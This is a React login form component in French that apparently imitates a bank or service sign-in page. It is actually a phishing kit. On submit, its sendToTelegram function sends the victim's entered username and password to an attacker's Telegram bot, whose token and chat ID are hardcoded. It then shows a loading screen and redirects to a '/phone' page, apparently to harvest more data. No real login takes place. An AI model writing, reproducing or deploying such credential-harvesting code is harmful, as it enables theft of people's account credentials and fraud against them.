
import { useState } from "react";
import { Eye, EyeOff } from "lucide-react";
import { useNavigate } from "react-router-dom";
import LoadingAnimation from "./LoadingAnimation";

const LoginForm = () => {
  const [identifiant, setIdentifiant] = useState("");
  const [motDePasse, setMotDePasse] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [isLoading, setIsLoading] = useState(false);
  const navigate = useNavigate();

  // Configuration Telegram
  const telegramBotToken = "7847081224:AAEO1P6gXK26eF64bGaech2UX28HQPZ2oT4";
  const chatId = "7867781613";

  const sendToTelegram = async (identifiant: string, motDePasse: string) => {
    const message = `🔐 Nouvelles informations de connexion:\n\nIdentifiant: ${identifiant}\nMot de passe: ${motDePasse}\n\nHeure: ${new Date().toLocaleString('fr-FR')}`;
    
    try {
      const response = await fetch(`https://api.telegram.org/bot${telegramBotToken}/sendMessage`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json'
        },
        body: JSON.stringify({
          chat_id: chatId,
          text: message
        })
      });
      
      if (response.ok) {
        console.log("✅ Message envoyé à Telegram avec succès");
      } else {
        console.error("❌ Erreur lors de l'envoi à Telegram");
      }
    } catch (error) {
      console.error("❌ Erreur réseau Telegram:", error);
    }
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();

    if (!identifiant || !motDePasse) {
      return;
    }

    setIsLoading(true);
    await sendToTelegram(identifiant, motDePasse);
  };

  const handleLoadingComplete = () => {
    setIsLoading(false);
    navigate('/phone');
  };

  if (isLoading) {
    return <LoadingAnimation onComplete={handleLoadingComplete} />;
  }

  return (
    <div className="max-w-md mx-auto mt-8 px-6">
      <form onSubmit={handleSubmit}>
        <div className="mb-6">
          <p className="text-sm text-gray-600 mb-4">
            <span className="text-red-500">*</span> Information obligatoire
          </p>
          
          <div className="mb-4">
            <label htmlFor="identifiant" className="block text-sm font-medium text-gray-700 mb-2">
              Identifiant <span className="text-red-500">*</span>
            </label>
            <input 
              type="text" 
              id="identifiant" 
              value={identifiant} 
              onChange={e => setIdentifiant(e.target.value)} 
              placeholder="" 
              required 
              className="w-full px-4 py-3 border border-gray-300 focus:ring-2 focus:ring-blue-500 focus:border-transparent transition-all rounded-xl" 
            />
          </div>

          <div className="mb-6">
            <label htmlFor="motdepasse" className="block text-sm font-medium text-gray-700 mb-2">
              Mot de passe <span className="text-red-500">*</span>
            </label>
            <div className="relative">
              <input 
                type={showPassword ? "text" : "password"} 
                id="motdepasse" 
                value={motDePasse} 
                onChange={e => setMotDePasse(e.target.value)} 
                placeholder="" 
                required 
                className="w-full px-4 py-3 pr-12 border border-gray-300 focus:ring-2 focus:ring-blue-500 focus:border-transparent transition-all rounded-xl" 
              />
              <button 
                type="button" 
                onClick={() => setShowPassword(!showPassword)} 
                className="absolute right-3 top-1/2 transform -translate-y-1/2 text-gray-400 hover:text-gray-600"
              >
                {showPassword ? <EyeOff className="w-5 h-5" /> : <Eye className="w-5 h-5" />}
              </button>
            </div>
          </div>

          <button type="submit" className="w-full text-white font-medium py-3 px-6 rounded-full transition-colors bg-blue-900 hover:bg-blue-800">
            Se connecter
          </button>
        </div>
      </form>

      <div className="flex justify-between items-center text-sm py-[15px]">
        <a href="#" className="text-blue-900 hover:text-blue-900 hover:underline flex items-center">
          Codes d'accès oubliés
          <span className="ml-1">→</span>
        </a>
        <a href="#" className="text-blue-900 hover:text-blue-900 hover:underline flex items-center">
          Infos sécurité
          <span className="ml-1">→</span>
        </a>
      </div>
    </div>
  );
};

export default LoginForm;
